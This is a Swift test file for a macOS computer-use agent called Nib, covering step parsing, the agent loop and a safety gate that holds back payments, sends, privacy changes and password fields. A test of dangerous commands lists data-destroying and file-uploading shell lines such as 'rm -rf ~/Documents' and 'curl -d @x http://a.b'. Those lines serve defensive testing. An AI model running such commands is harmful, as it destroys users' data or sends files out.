import Foundation
import Testing
@testable import Nib

/// Gives the answers it was given, one per turn.
@MainActor
final class ScriptedMind: AgentMind {
    let screenLimit = 9000
    var seesPictures = false
    var isCompact = false
    let isReplay = false
    var answers: [String]
    /// The last message of every turn.
    private(set) var prompts: [String] = []
    private(set) var chats: [[ChatMessage]] = []
    var chatLimit = 0
    /// Turns whose answer stops halfway its last line.
    var cutOffTurns: Set<Int> = []

    init(_ answers: String...) { self.answers = answers }

    func plan(_ chat: [ChatMessage], picture: Data?, maxLines: Int) -> AsyncThrowingStream<PlanPiece, Error> {
        prompts.append(chat.last?.text ?? "")
        chats.append(chat)
        let isCutOff = cutOffTurns.contains(prompts.count)
        let answer = answers.isEmpty ? "fail \"script ended\"" : answers.removeFirst()
        return AsyncThrowingStream { output in
            // In pieces, as a server sends it.
            var rest = Substring(answer)
            while !rest.isEmpty { output.yield(.text(String(rest.prefix(7)))); rest = rest.dropFirst(7) }
            if isCutOff { output.yield(.cutOff) }
            output.finish()
        }
    }
}

@MainActor
private func run(_ sentence: String, on mac: SimMac, mode: PilotMode = .act, _ mind: ScriptedMind) async -> (AgentResult, AgentLoop) {
    let request = TaskRequest(sentence: sentence, mode: mode)
    let loop = AgentLoop(request: request, mind: mind, hands: mac, gate: SafetyGate(request: request))
    return (await loop.run(), loop)
}

struct PlanLineTests {
    @Test func readsEveryStep() {
        #expect(PlanLine.parse("click 12") == .click(.element(12), .single))
        #expect(PlanLine.parse("double 3") == .click(.element(3), .double))
        #expect(PlanLine.parse("click \"Save as…\"") == .click(.named("Save as…"), .single))
        #expect(PlanLine.parse("click @ 512 300") == .click(.spot(x: 512, y: 300), .single))
        #expect(PlanLine.parse(#"type 7 "Hoi \"Anna\"\nGroet""#) == .type("Hoi \"Anna\"\nGroet", into: 7))
        #expect(PlanLine.parse("type \"los\"") == .type("los", into: nil))
        #expect(PlanLine.parse("press cmd+shift+s") == .press(KeyPress(key: "s", modifiers: [.command, .shift]), times: 1))
        #expect(PlanLine.parse("press tab 3x") == .press(KeyPress(key: "tab"), times: 3))
        #expect(PlanLine.parse("drag 3 9") == .drag(from: 3, to: 9))
        #expect(PlanLine.parse("menu \"File > Export > PDF…\"") == .menu(["File", "Export", "PDF…"]))
        #expect(PlanLine.parse("done \"Klaar\"") == .done("Klaar"))
        #expect(PlanLine.parse("look") == .look)
    }

    @Test func writtenStepsReadTheSame() {
        let steps: [AgentStep] = [.click(.element(4), .right), .click(.named("A \"b\""), .single), .set(6, false), .type("regel 1\nregel 2", into: 2), .press(KeyPress(key: "return", modifiers: [.command]), times: 2),
                                  .scroll(.down, over: 5), .drag(from: 1, to: 2), .open("Notes"), .menu(["File", "New"]), .wait(3), .look, .say("a"), .note("b"), .ask("c"), .show(4, "d"), .answer("e"), .done("f"), .fail("g")]
        for step in steps {
            let line = PlanLine.line(for: step)
            #expect(line.flatMap { PlanLine.parse($0) } == step, "\(line ?? "nil")")
        }
    }

    @Test func rubbishIsNoStep() {
        for line in ["", "I will click the button", "click", "type 3", "press", "open", "```", "drag 3"] { #expect(PlanLine.parse(line) == nil, "\(line)") }
    }
}

@MainActor struct TaskRequestTests {
    @Test(arguments: [("Laat zien waar ik de donkere modus aanzet", PilotMode.show, false), ("how do I export this as pdf", .show, false), ("Wat staat er in deze mail?", .act, true), ("vat deze pagina samen", .act, true),
                      ("Kun je de mail van Anna openen?", .act, false), ("Hey Nib, zet wifi uit", .act, false), ("How much was the KPN bill", .act, true)])
    func readsWhatIsWanted(sentence: String, mode: PilotMode, isQuestion: Bool) {
        let request = TaskRequest(sentence: sentence)
        #expect(request.mode == mode)
        #expect(request.isQuestion == isQuestion)
    }

    @Test func whatYouWantToKnowEndsWithAnAnswer() async {
        // One verb, two things to do: the end is looked at once more.
        #expect(!TaskRequest(sentence: "Zet het opstartgeluid uit en de donkere modus aan").isSimple)
        #expect(TaskRequest(sentence: "Zet het opstartgeluid uit").isSimple)
        #expect(TaskRequest(sentence: "Zoek op Wikipedia hoeveel inwoners Rotterdam heeft").wantsToKnow)
        #expect(TaskRequest(sentence: "find out when the train to Utrecht leaves").wantsToKnow)
        #expect(!TaskRequest(sentence: "Zoek de mail van Anna").wantsToKnow)
        #expect(!TaskRequest(sentence: "Zet de donkere modus aan").wantsToKnow)
        let request = TaskRequest(sentence: "Zoek op hoeveel inwoners Rotterdam heeft")
        let mind = ScriptedMind("note \"672.330 inwoners\"\ndone \"Opgeslagen\"", "done \"Klaar\"")
        let loop = AgentLoop(request: request, mind: mind, hands: SimMac.office(), gate: SafetyGate(request: request))
        #expect(await loop.run() == .answer("672.330 inwoners"))
        let question = TaskRequest(sentence: "Wat staat er in het nieuws over de trein?")
        let other = AgentLoop(request: question, mind: ScriptedMind("note \"De trein rijdt weer\"\nanswer \"Ik heb het nieuws genoteerd\""), hands: SimMac.office(), gate: SafetyGate(request: question))
        #expect(await other.run() == .answer("De trein rijdt weer"))
    }

    @Test func aNumberFromMemoryIsNoticed() async {
        #expect(AgentLoop.numbers(in: "Op 1 januari 672.330, € 48,50 om 14:35.") == ["672330", "4850", "1435"])
        let request = TaskRequest(sentence: "Hoeveel inwoners heeft Rotterdam?")
        func office() -> SimMac { let mac = SimMac.office(); mac.front = "Safari"; mac.state["url"] = "nl.wikipedia.org/wiki/Rotterdam"; return mac }
        let honest = AgentLoop(request: request, mind: ScriptedMind("answer \"657.000\"", "answer \"672.330\""), hands: office(), gate: SafetyGate(request: request))
        #expect(await honest.run() == .answer("672.330"))
        let stubborn = AgentLoop(request: request, mind: ScriptedMind("answer \"657.000\"", "answer \"657.000\""), hands: office(), gate: SafetyGate(request: request))
        guard case .answer(let text) = await stubborn.run() else { Issue.record("no answer"); return }
        #expect(text.contains("Let op"))
        // Answered before it had looked.
        let early = ScriptedMind("open \"Notes\"\nanswer \"Rood\"", "answer \"Blauw\"")
        let loop = AgentLoop(request: TaskRequest(sentence: "Wat staat er in mijn notitie?"), mind: early, hands: SimMac.office(), gate: SafetyGate(request: request))
        #expect(await loop.run() == .answer("Blauw"))
    }

    @Test func dropsTheName() {
        #expect(TaskRequest(sentence: "Hey Nib, zet wifi uit").text == "zet wifi uit")
        #expect(TaskRequest.isAddressed("Nib open Mail"))
        #expect(!TaskRequest.isAddressed("open Mail"))
        #expect(!TaskRequest.isAddressed("nibbling is fun"))
    }

    @Test func listOfTasks() {
        let tasks = TaskRequest.list("- open Mail\n2. zoek de factuur\n\n[ ] archiveer die mail", mode: .act)
        #expect(tasks.map(\.text) == ["open Mail", "zoek de factuur", "archiveer die mail"])
    }
}

@MainActor
struct ScreenTableTests {
    @Test func numbersCountFromOneAndPointBack() {
        let mac = SimMac.office()
        mac.front = "Mail"
        let snapshot = mac.snapshot()
        let table = ScreenTable(snapshot)
        #expect(table.text.hasPrefix("1 button \"New Message\""))
        #expect(table.id(of: 1).map { snapshot.elements[$0].label } == "New Message")
        #expect(table.id(of: 0) == nil)
        #expect(table.id(of: 999) == nil)
    }

    @Test func dialogsSurviveATightLimit() {
        let mac = SimMac.office()
        mac.front = "Mail"
        mac.state["compose"] = "new"
        let table = ScreenTable(mac.snapshot(), limit: 330)
        #expect(table.text.contains("button \"Send\""))
        #expect(table.text.contains("dialog"))
        #expect(table.leftOut > 0)
        #expect(table.text.count <= 360)
    }
}

@MainActor
struct AgentLoopTests {
    @Test func worksThroughSeveralScreens() async {
        let mac = SimMac.office()
        let mind = ScriptedMind("open \"Notes\"", "click 1", "type 5 \"Melk en brood\"\ndone \"Staat in Notities\"", "done \"Staat in Notities\"")
        let (result, loop) = await run("Zet melk en brood in een nieuwe notitie", on: mac, mind)
        #expect(result == .done("Staat in Notities"))
        #expect(mac.state["note"] == "Melk en brood")
        #expect(loop.looks == 4)
        #expect(mind.prompts[1].contains("App in front: Notes"))
    }

    @Test func aSwitchThatIsRightStaysThatWay() async {
        let mac = SimMac.office()
        mac.front = "Safari"; mac.state["url"] = "form.example"
        let number = ScreenTable(mac.snapshot()).number(of: "Ik wil de nieuwsbrief", in: mac.snapshot())
        let (result, _) = await run("Meld me aan zonder nieuwsbrief", on: mac, ScriptedMind("set \(number) off\ndone \"ok\"", "done \"ok\""))
        #expect(result.isGood)
        #expect(mac.state["news"] == nil)
        _ = await run("Zet de nieuwsbrief aan", on: mac, ScriptedMind("set \(number) on\ndone \"ok\"", "done \"ok\""))
        #expect(mac.state["news"] == "on")
    }

    @Test func whatIsDoneIsSkippedAndTheRestGoesOn() async {
        let mac = SimMac.office()
        mac.front = "Safari"; mac.state["url"] = "github.com/pull/41"
        let merge = ScreenTable(mac.snapshot()).number(of: "Merge pull request", in: mac.snapshot())
        mac.state["mergeAsked"] = "yes"
        let confirm = ScreenTable(mac.snapshot()).number(of: "Confirm merge", in: mac.snapshot())
        mac.state["mergeAsked"] = nil
        let (result, _) = await run("Merge deze pull request", on: mac, ScriptedMind("click \(merge)", "click \(merge)\nclick \(confirm)", "done \"ok\""))
        #expect(result.isGood)
        #expect(mac.state["merged"] == "yes")
        #expect(mac.countdowns.count == 2)
    }

    /// "… als alle checks groen zijn": the merge is held back once, and may then really happen.
    @Test func aConditionHoldsBackOnlyOnce() async throws {
        let mac = SimMac.office()
        mac.front = "Safari"
        mac.state["url"] = "github.com/pull/41"
        let merge = ScreenTable(mac.snapshot()).number(of: "Merge pull request", in: mac.snapshot())
        let mind = ScriptedMind("click \(merge)", "note \"Alle checks zijn groen\"\nclick \(merge)", "done \"Gemerged\"")
        _ = await run("Merge deze pull request als alle checks groen zijn", on: mac, mind)
        #expect(mac.state["mergeAsked"] == "yes")
        #expect(try #require(mind.prompts.dropFirst().first).contains("the task has a condition"))
    }

    /// A small model picked the invoice when it was asked to throw away a photo.
    @Test func theWrongFileIsNotThrownAway() async {
        let mac = SimMac.office()
        let table = ScreenTable(mac.snapshot())
        let invoice = table.number(of: "factuur-2026-114.pdf", in: mac.snapshot()), photo = table.number(of: "foto-strand.jpg", in: mac.snapshot())
        let mind = ScriptedMind("click \(invoice)\npress cmd+delete", "click \(photo)\npress cmd+delete", "done \"De foto is weg\"")
        let (result, _) = await run("Gooi de foto van het strand weg", on: mac, mind)
        #expect(result.isGood)
        #expect(mac.state["trashed foto-strand.jpg"] == "yes")
        #expect(mac.state["trashed factuur-2026-114.pdf"] == nil)
        #expect(mac.countdowns == ["Delete “foto-strand.jpg”"])
        #expect(TaskRequest(sentence: "Verwijder dit bestand").isAbout("factuur-2026-114.pdf"))
        #expect(TaskRequest(sentence: "Verwijder de facturen").isAbout("factuur-2026-114.pdf"))
        #expect(TaskRequest(sentence: "Verwijder de nieuwsbrief").isAbout("Weekend deals, onze nieuwsbrief"))
        #expect(!TaskRequest(sentence: "Verwijder de nieuwsbrief").isAbout("Overleg budget, Anna"))
    }

    @Test func aFailedCheckGoesOn() async {
        let mac = SimMac.office()
        let mind = ScriptedMind("open \"System Settings\"\ndone \"Klaar\"", "click 6", "click 10\ndone \"Donker\"", "done \"Donker\"")
        let (result, _) = await run("Zet de donkere modus aan", on: mac, mind)
        #expect(result.isGood)
        #expect(mac.state["look"] == "dark")
    }

    @Test func sendingCountsDownAndMayBeStopped() async {
        let mac = SimMac.office()
        mac.front = "Mail"; mac.state["compose"] = "new"; mac.state["to"] = "Anna"; mac.state["body"] = "Hoi"
        let number = ScreenTable(mac.snapshot()).number(of: "Send", in: mac.snapshot())
        mac.saysYes = false
        let (result, _) = await run("Stuur dit bericht", on: mac, ScriptedMind("click \(number)"))
        #expect(result == .stopped)
        #expect(mac.countdowns.count == 1)
        #expect(mac.state["sent"] == nil)
    }

    @Test func whatNobodyAskedForNeedsAYes() async {
        let mac = SimMac.office()
        mac.front = "Mail"; mac.state["mail"] = "Overleg budget"
        let number = ScreenTable(mac.snapshot()).number(of: "Delete", in: mac.snapshot())
        mac.saysYes = false
        let (result, _) = await run("Lees de mail van Anna", on: mac, ScriptedMind("click \(number)"))
        #expect(!result.isGood)
        #expect(mac.confirmed.count == 1)
        #expect(mac.state["deleted"] == nil)
    }

    @Test func privacySettingsAreRefused() async {
        let mac = SimMac.office()
        mac.front = "System Settings"; mac.state["pane"] = "Privacy & Security"
        let number = ScreenTable(mac.snapshot()).number(of: "Allow Zoom to use the camera", in: mac.snapshot())
        let mind = ScriptedMind("click \(number)", "click \(number)", "click \(number)")
        let (result, _) = await run("Geef Zoom toegang tot de camera", on: mac, mind)
        #expect(!result.isGood)
        #expect(mac.state["camera"] == nil)
    }

    @Test func theSameUselessStepEnds() async {
        let mac = SimMac.office()
        mac.front = "Calendar"
        let (result, loop) = await run("Ga naar vandaag", on: mac, ScriptedMind("click 2", "click 2", "click 2", "click 2", "click 2"))
        #expect(!result.isGood)
        #expect(loop.looks <= 4)
    }

    @Test func numbersThatDoNotExistAreHeard() async {
        let mac = SimMac.office()
        let mind = ScriptedMind("click 99", "fail \"nee\"")
        _ = await run("Klik ergens", on: mac, mind)
        #expect(mind.prompts[1].contains("There is no number 99"))
        #expect(mac.events.isEmpty)
    }

    @Test func proseIsCorrectedThenGivenUp() async {
        let mac = SimMac.office()
        let mind = ScriptedMind("I would open Notes", "Sure!", "Let me help")
        let (result, _) = await run("Open mijn notities en lees ze", on: mac, mind)
        #expect(!result.isGood)
        #expect(mind.prompts.count == 3)
        #expect(mind.prompts[1].contains("isn't a step"))
    }

    @Test func aThingThatMovedIsLookedUpAgain() async {
        let mac = SimMac.office()
        mac.front = "Mail"
        mac.beforeStep = { mac, _ in if mac.events.isEmpty, mac.looks == 1 { mac.front = "Finder" } }
        let mind = ScriptedMind("click 3", "fail \"x\"")
        _ = await run("Open de mail van Anna", on: mac, mind)
        #expect(mac.events.isEmpty)
        #expect(mind.prompts.count == 2)
        #expect(mind.prompts[1].contains("wasn't possible"))
    }

    @Test func rehearsingTouchesNothing() async {
        let mac = SimMac.office()
        let (result, _) = await run("Oefen: maak een notitie", on: mac, ScriptedMind("open \"Notes\"\nclick 1\ndone \"Er is een notitie\""))
        #expect(result.isGood)
        #expect(mac.events.isEmpty)
    }

    @Test func showingPointsAndWaits() async {
        let mac = SimMac.office()
        mac.front = "System Settings"
        let (result, _) = await run("Laat zien waar de donkere modus zit", on: mac, ScriptedMind("show 6 \"Klik op Appearance\"", "show 10 \"Kies Dark\"", "done \"Dat is het\""))
        #expect(result.isGood)
        #expect(mac.shown == ["Appearance", "Dark"])
        #expect(mac.events.isEmpty)
    }

    /// A small model said "dark mode is on" after only pointing at it.
    @Test func showingNeverSaysThatSomethingChanged() async {
        let mac = SimMac.office()
        mac.front = "System Settings"
        let (result, _) = await run("Laat zien waar de donkere modus zit", on: mac, ScriptedMind("show 6 \"Klik op Appearance\"", "done \"Donkere modus is ingeschakeld\""))
        #expect(result == .done("Dat was het. Er is niets veranderd."))
    }

    /// "set … off" on one choice out of several does nothing, and the model hears it.
    @Test func aChoiceCantBePutOff() async throws {
        let mac = SimMac.office()
        mac.front = "System Settings"
        mac.state["pane"] = "Appearance"
        let mind = ScriptedMind("set 10 off\ndone \"Donkere modus aan\"", "click 10\ndone \"Donkere modus aan\"", "done \"Donkere modus aan\"")
        _ = await run("Zet het geluid uit en de donkere modus aan", on: mac, mind)
        #expect(try #require(mind.prompts.dropFirst().first).contains("one choice out of several"))
        #expect(mac.state["look"] == "dark")
    }

    /// What a small model wrote: Calendar first, and then the line that never needed it.
    @Test func anAppointmentNeedsNoCalendarApp() async {
        let mac = SimMac.office()
        let (result, _) = await run("Herinner me op 4 januari 2027 om 9 uur aan de factuur van KPN", on: mac, ScriptedMind("open \"Reminders\"\nremind \"Factuur KPN\" \"2027-01-04 09:00\"\ndone \"Herinnering gezet\"", "done \"Herinnering gezet\""))
        #expect(result.isGood)
        #expect(mac.state["reminders"]?.contains("KPN") == true)
        #expect(mac.front != "Reminders")
        let other = SimMac.office()
        _ = await run("Herinner me op 4 januari 2027 om 9 uur aan de factuur van KPN", on: other, ScriptedMind("event \"Factuur KPN\" \"2027-01-04 09:00\" 60\ndone \"Gepland\"", "done \"Gepland\""))
        #expect(other.state["reminders"]?.contains("KPN") == true)
        #expect(!TaskRequest(sentence: "Verwijder de afspraak van vrijdag uit mijn agenda").plansSomething)
        #expect(!TaskRequest(sentence: "Wat staat er vrijdag in mijn agenda?").plansSomething)
    }

    @Test func askingUsesTheReply() async {
        let mac = SimMac.office()
        mac.reply = "die van Pieter"
        let mind = ScriptedMind("ask \"Welke mail?\"", "done \"ok\"")
        _ = await run("Archiveer die mail", on: mac, mind)
        #expect(mac.questions == ["Welke mail?"])
        #expect(mind.prompts[1].contains("die van Pieter"))
    }

    @Test func stoppingEndsIt() async {
        let mac = SimMac.office()
        let request = TaskRequest(sentence: "Open Notes")
        let loop = AgentLoop(request: request, mind: ScriptedMind("open \"Notes\"\nclick 1\nclick 1"), hands: mac, gate: SafetyGate(request: request))
        mac.beforeStep = { _, _ in loop.stop() }
        #expect(await loop.run() == .stopped)
        #expect(mac.events.count <= 1)
    }

    @Test func tooManyStepsEnds() async {
        let mac = SimMac.office()
        let mind = ScriptedMind()
        mind.answers = (0..<40).map { "open \"\($0 % 2 == 0 ? "Notes" : "Mail")\"" }
        let (result, loop) = await run("Doe iets", on: mac, mind)
        #expect(!result.isGood)
        #expect(loop.looks <= 25)
    }

    @Test func clickingAnAppByNameOpensIt() async {
        let mac = SimMac.office()
        _ = await run("Open Slack", on: mac, ScriptedMind("click \"Slack\"", "done \"ok\"", "done \"ok\""))
        #expect(mac.front == "Slack")
    }

    @Test func aRoutineNeedsNoModel() async {
        let mac = SimMac.office()
        let request = TaskRequest(sentence: "Zet de donkere modus aan")
        let first = AgentLoop(request: request, mind: ScriptedMind("open \"System Settings\"", "click 6", "click 10", "done \"ok\""), hands: mac, gate: SafetyGate(request: request))
        var steps: [RecordedStep] = []
        first.onStep = { if $0.state == .done, let recorded = $0.recorded { steps.append(recorded) } }
        #expect(await first.run().isGood)
        #expect(steps.count == 3)

        let again = SimMac.office()
        let mind = RoutineMind(Routine(name: "donker", request: request, steps: steps), next: nil) { again.lastView }
        let loop = AgentLoop(request: request, mind: mind, hands: again, gate: SafetyGate(request: request))
        #expect(await loop.run().isGood)
        #expect(again.state["look"] == "dark")
        #expect(!mind.hasHandedOver)
    }

    @Test func aRoutineHandsOverWhenAThingIsGone() async {
        let mac = SimMac.office()
        mac.front = "Mail"
        let request = TaskRequest(sentence: "Archiveer de mail van Bol")
        var element = ScreenElement(id: 0, parent: nil, kind: .row, label: "Bol.com, bestelling", frame: CGRect(x: 0, y: 0, width: 10, height: 10))
        element.end = 1
        var snapshot = ScreenSnapshot()
        snapshot.appName = "Mail"; snapshot.bundleID = "com.apple.mail"; snapshot.elements = [element]
        let view = AgentView(snapshot: snapshot, table: ScreenTable(snapshot))
        let recorded = RecordedStep(.click(.element(1), .single), in: view)
        #expect(recorded != nil)
        let real = ScriptedMind("fail \"geen mail van Bol\"")
        let mind = RoutineMind(Routine(name: "bol", request: request, steps: recorded.map { [$0] } ?? []), next: real) { mac.lastView }
        let loop = AgentLoop(request: request, mind: mind, hands: mac, gate: SafetyGate(request: request))
        #expect(await loop.run() == .failed("geen mail van Bol"))
        #expect(mind.hasHandedOver)
    }
}

struct SafetyGateTests {
    private func check(_ sentence: String, _ step: AgentStep, app: String = "com.apple.Safari", _ element: ScreenElement? = nil, countsDown: Bool = true) -> SafetyGate.Verdict {
        var snapshot = ScreenSnapshot()
        snapshot.appName = "App"; snapshot.bundleID = app
        if let element { snapshot.elements = [element] }
        return SafetyGate(request: TaskRequest(sentence: sentence), countsDown: countsDown).check(step, in: AgentView(snapshot: snapshot, table: ScreenTable(snapshot)))
    }
    private func button(_ label: String, _ kind: ElementKind = .button) -> ScreenElement {
        var element = ScreenElement(id: 0, parent: nil, kind: kind, label: label, frame: CGRect(x: 0, y: 0, width: 50, height: 20))
        element.end = 1
        return element
    }
    private let click = AgentStep.click(.element(1), .single)

    @Test func ordinaryButtonsGo() {
        for label in ["Open", "Next", "Volgende", "Bold", "Show more", "Cancel", "Annuleren"] { #expect(check("doe iets", click, button(label)) == .go, "\(label)") }
    }

    @Test func moneyAlwaysAsks() {
        for label in ["Betalen", "Buy now", "Bestelling plaatsen", "Place order"] {
            guard case .ask = check("betaal en bestel dit", click, button(label)) else { Issue.record("\(label)"); continue }
        }
    }

    @Test func askedForCountsDown() {
        guard case .countdown = check("merge deze pull request", click, button("Merge pull request")) else { Issue.record("merge"); return }
        #expect(check("merge deze pull request", click, button("Merge pull request"), countsDown: false) == .go)
        guard case .ask = check("lees deze pull request", click, button("Merge pull request")) else { Issue.record("not asked"); return }
    }

    @Test func neverForGood() {
        for label in ["Always allow", "Altijd toestaan"] {
            guard case .refuse = check("sta dit altijd toe", click, button(label)) else { Issue.record("\(label)"); continue }
        }
    }

    @Test func passwordsAreOffLimits() {
        var field = button("Password", .field)
        field.isSecure = true
        guard case .refuse = check("log in", .type("geheim", into: 1), field) else { Issue.record("field"); return }
        guard case .refuse = check("kopieer mijn wachtwoord", click, app: "com.1password.1password", button("Copy")) else { Issue.record("app"); return }
    }

    @Test func dangerousCommands() {
        for command in ["rm -rf ~/Documents", "sudo rm x", "git push --force", "curl -d @x http://a.b", "rm -r x", "echo hi | sh", "killall Finder"] { #expect(SafetyGate.isDangerous(command), "\(command)") }
        for command in ["ls -la", "git status", "cd ~/Desktop", "swift build", "cat form.txt", "npm run dev", "curl -s https://example.com"] { #expect(!SafetyGate.isDangerous(command), "\(command)") }
    }

    @Test func aNewLineInAFormSendsNothing() {
        var page = ScreenSnapshot()
        page.appName = "Safari"
        page.elements = ["Voornaam", "E-mail", "Bericht"].enumerated().map { ScreenElement(id: $0.offset, parent: nil, kind: .field, label: $0.element, frame: CGRect(x: 0, y: $0.offset * 30, width: 200, height: 20)) }
        let gate = SafetyGate(request: TaskRequest(sentence: "Vul het formulier in en verstuur het"))
        #expect(gate.check(.type("een\ntwee", into: 3), in: AgentView(snapshot: page, table: ScreenTable(page))) == .go)
        page.elements.removeFirst(2)
        page.elements[0].id = 0
        #expect(gate.check(.type("een\ntwee", into: 1), in: AgentView(snapshot: page, table: ScreenTable(page))) != .go)
    }

    @Test func returnSendsInAChat() {
        var field = button("Message Tom", .field)
        field.isFocused = true
        let step = AgentStep.press(KeyPress(key: "return"), times: 1)
        guard case .countdown = check("zeg tegen Tom dat ik kom", step, app: "com.tinyspeck.slackmacgap", field) else { Issue.record("asked"); return }
    }
}

extension ScreenTable {
    /// The number of the thing with this name.
    func number(of label: String, in snapshot: ScreenSnapshot) -> Int {
        numbered.first { snapshot.elements[$0.id].label == label }?.number ?? 0
    }
}

struct GrammarTests {
    /// What the grammar lets a model write, the parser must read, and the tips must be writable.
    @Test func keysInTheTipsAreInTheGrammar() {
        let grammar = PlanLine.grammar(maxLines: 5, allowsSpots: true)
        for key in ["enter", "delete", "tab", "space", "esc", "plus", "minus", "pagedown"] {
            #expect(grammar.contains("\"\(key)\""), "\(key)")
            #expect(PlanLine.parse("press cmd+\(key)") != nil, "\(key)")
        }
    }
}

/// One conversation per task: the screen once, then only what is different.
@MainActor
struct AgentChatTests {
    private func table(_ labels: [String], after old: ScreenTable? = nil) -> ScreenTable {
        var snapshot = ScreenSnapshot()
        snapshot.elements = labels.enumerated().map { index, label in
            let isText = label.hasPrefix("“")
            var element = ScreenElement(id: index, parent: nil, kind: isText ? .text : .button, label: label, frame: CGRect(x: 0, y: index * 30, width: 100, height: 20))
            element.end = index + 1
            return element
        }
        return ScreenTable(snapshot, after: old)
    }

    @Test func thingsKeepTheirNumber() {
        let first = table(["Back", "Search", "Reply", "Archive", "“3 messages"])
        let second = table(["Back", "Search", "Forward", "Reply", "Archive", "“4 messages"], after: first)
        #expect(second.numbered.map(\.number) == [1, 2, 5, 3, 4])
        #expect(second.changes?.contains("New, below 2:\n5 button \"Forward\"") == true)
        #expect(second.changes?.contains("No longer there: \"“3 messages\"") == true)
        // A number that is gone never means something else.
        let third = table(["Back", "Search", "Reply", "Archive", "Delete"], after: second)
        #expect(third.numbered.map(\.number) == [1, 2, 3, 4, 6])
        #expect(third.changes?.contains("Gone: 5") == true)
        #expect(table(["Back", "Search", "Reply", "Archive", "Delete"], after: third).changes == "")
    }

    @Test func anotherScreenIsAWholeNewList() {
        let first = table(["Back", "Search", "Reply", "Archive"])
        let second = table(["Cancel", "Add", "Reply"], after: first)
        #expect(second.changes == nil)
        #expect(second.numbered.map(\.number) == [5, 6, 7])
        #expect(ScreenTable.ranges([3, 7, 8, 9, 12]) == "3, 7-9, 12")
    }

    @Test func aStateIsAChangeNotANewThing() {
        let mac = SimMac.office()
        mac.front = "Safari"; mac.state["url"] = "form.example"
        let first = ScreenTable(mac.snapshot())
        mac.state["first"] = "Jan"
        let second = ScreenTable(mac.snapshot(), after: first)
        #expect(second.numbered.map(\.number) == first.numbered.map(\.number))
        #expect(second.changes?.contains("field \"Voornaam\" = \"Jan\"") == true)
        #expect(second.changes?.contains("New") == false)
    }

    @Test func onlyTellsWhatIsNew() async {
        let mac = SimMac.office()
        let mind = ScriptedMind("open \"Mail\"", "click 9", "click 14", "done \"ok\"")
        mind.chatLimit = 60_000
        let request = TaskRequest(sentence: "Lees de mail van Anna en antwoord dat het goed is")
        let loop = AgentLoop(request: request, mind: mind, hands: mac, gate: SafetyGate(request: request))
        _ = await loop.run()
        #expect(mind.chats.count == 4)
        // Every message that was told stays exactly as it was.
        for (earlier, later) in zip(mind.chats, mind.chats.dropFirst()) { #expect(Array(later.prefix(earlier.count)) == earlier) }
        #expect(mind.prompts[1].contains("a new list"))
        #expect(mind.prompts[2].contains("Changed in the list"))
        #expect(mind.prompts[2].count < mind.prompts[1].count)
        #expect(mind.chats[2].map(\.role) == [.system, .user, .assistant, .user, .assistant, .user])
    }

    @Test func readingTheSameTextAgainEnds() async {
        let mac = SimMac.office()
        let mind = ScriptedMind("open \"Mail\"", "click 9", "read 14", "read 14", "read 14", "read 8", "read 8")
        mind.chatLimit = 60_000
        let request = TaskRequest(sentence: "Zoek uit wat Anna schrijft")
        let loop = AgentLoop(request: request, mind: mind, hands: mac, gate: SafetyGate(request: request))
        let result = await loop.run()
        #expect(!result.isGood)
        #expect(mind.prompts.count == 6)
    }

    @Test func aLongConversationStartsAfresh() async {
        let mac = SimMac.office()
        let mind = ScriptedMind("open \"Mail\"", "open \"Notes\"", "open \"Mail\"", "fail \"x\"")
        mind.chatLimit = AgentPrompt.system(mode: .act, isCompact: false).count + 1500
        let request = TaskRequest(sentence: "Kijk rond")
        let loop = AgentLoop(request: request, mind: mind, hands: mac, gate: SafetyGate(request: request))
        _ = await loop.run()
        let last = mind.chats.last ?? []
        #expect(last.count < 7)
        #expect(mind.chats.contains { $0.count == 2 && $0[1].text.contains("So far:") })
    }

    @Test func halfALineIsNeverTyped() async {
        let mac = SimMac.office()
        mac.front = "Notes"; mac.state["noteOpen"] = "yes"
        let number = ScreenTable(mac.snapshot()).number(of: "Note text", in: mac.snapshot())
        let mind = ScriptedMind("type \(number) \"Eerste deel van een lange", "type \(number) \"Kort\"\ndone \"ok\"", "done \"ok\"")
        mind.cutOffTurns = [1]
        let request = TaskRequest(sentence: "Schrijf een lange tekst in mijn notitie")
        let loop = AgentLoop(request: request, mind: mind, hands: mac, gate: SafetyGate(request: request))
        #expect(await loop.run().isGood)
        #expect(mac.events == ["type note"])
        #expect(mac.state["note"] == "Kort")
        #expect(mind.prompts[1].contains("stopped halfway"))
    }

    @Test func aSimpleThingNeedsNoSecondOpinion() async {
        let mac = SimMac.office()
        mac.front = "Notes"; mac.state["noteOpen"] = "yes"
        let number = ScreenTable(mac.snapshot()).number(of: "Note text", in: mac.snapshot())
        func asked(_ sentence: String) async -> Int {
            let mind = ScriptedMind("type \(number) \"Morgen bellen\"\ndone \"Staat erin\"", "done \"Staat erin\"")
            let request = TaskRequest(sentence: sentence)
            let loop = AgentLoop(request: request, mind: mind, hands: mac, gate: SafetyGate(request: request))
            #expect(await loop.run().isGood)
            return mind.prompts.count
        }
        #expect(await asked("Schrijf in deze notitie morgen bellen") == 1)
        #expect(await asked("Schrijf in deze notitie morgen bellen en stuur die naar Jeroen") == 2)
        #expect(await asked("Als er niets staat, schrijf dan morgen bellen") == 2)
    }

    @Test func aQuestionGetsTheWholeField() async {
        let long = (1...400).map { "regel \($0)" }.joined(separator: "\n")
        let mac = SimMac.office()
        mac.front = "Notes"; mac.state["noteOpen"] = "yes"; mac.state["note"] = long
        let asked = ScreenTable(mac.snapshot(), reading: true)
        #expect(asked.text.contains("regel 400"))
        let doing = ScreenTable(mac.snapshot())
        #expect(!doing.text.contains("regel 100"))
        #expect(doing.text.contains("more characters)"))
        // In a task the model can ask for it.
        let number = doing.number(of: "Note text", in: mac.snapshot())
        let mind = ScriptedMind("read \(number)", "fail \"x\"")
        let request = TaskRequest(sentence: "Mail de laatste regel van deze notitie aan Anna")
        _ = await AgentLoop(request: request, mind: mind, hands: mac, gate: SafetyGate(request: request)).run()
        #expect(mind.prompts[1].contains("regel 400"))
    }

    @Test func whatWasReadWhileTalkingIsNotToldTwice() async {
        let mac = SimMac.office()
        mac.front = "Mail"
        let snapshot = mac.snapshot(), table = ScreenTable(snapshot)
        let setting = AgentPrompt.setting(AgentPrompt.Turn(request: TaskRequest(text: ""), view: AgentView(snapshot: snapshot, table: table)), isCompact: false)
        let mind = ScriptedMind("fail \"x\"")
        mind.chatLimit = 60_000
        let request = TaskRequest(sentence: "Archiveer de mail van Bol")
        let loop = AgentLoop(request: request, mind: mind, hands: mac, gate: SafetyGate(request: request))
        loop.context.prepared = AgentLoop.Prepared(appName: "Mail", setting: setting, table: table)
        mac.state["mail"] = "Overleg budget"
        _ = await loop.run()
        #expect(mind.prompts[0].hasPrefix(setting))
